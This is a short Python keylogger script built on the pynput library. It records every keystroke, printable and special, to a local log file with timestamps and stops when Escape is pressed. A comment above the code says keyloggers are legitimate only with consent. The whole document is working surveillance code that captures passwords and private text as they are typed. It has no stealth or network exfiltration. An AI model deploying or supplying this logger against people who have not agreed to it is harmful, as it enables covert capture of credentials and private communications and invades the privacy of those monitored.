import pynput
from pynput.keyboard import Key, Listener
import logging
import datetime

# Ethical Note: Keyloggers can be used to monitor systems with explicit user consent.
# Unauthorized use is illegal and unethical. Ensure you have permission before deploying.

# Configure logging to save keystrokes to a file
log_dir = ""
logging.basicConfig(
    filename=(log_dir + "keylog.txt"),
    level=logging.DEBUG,
    format='%(asctime)s: %(message)s'
)

def on_press(key):
    try:
        # Log printable characters
        logging.info(str(key.char))
    except AttributeError:
        # Handle special keys (e.g., space, enter, shift)
        logging.info(str(key))

def on_release(key):
    # Stop keylogger on pressing escape
    if key == Key.esc:
        return False

# Start the keylogger
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()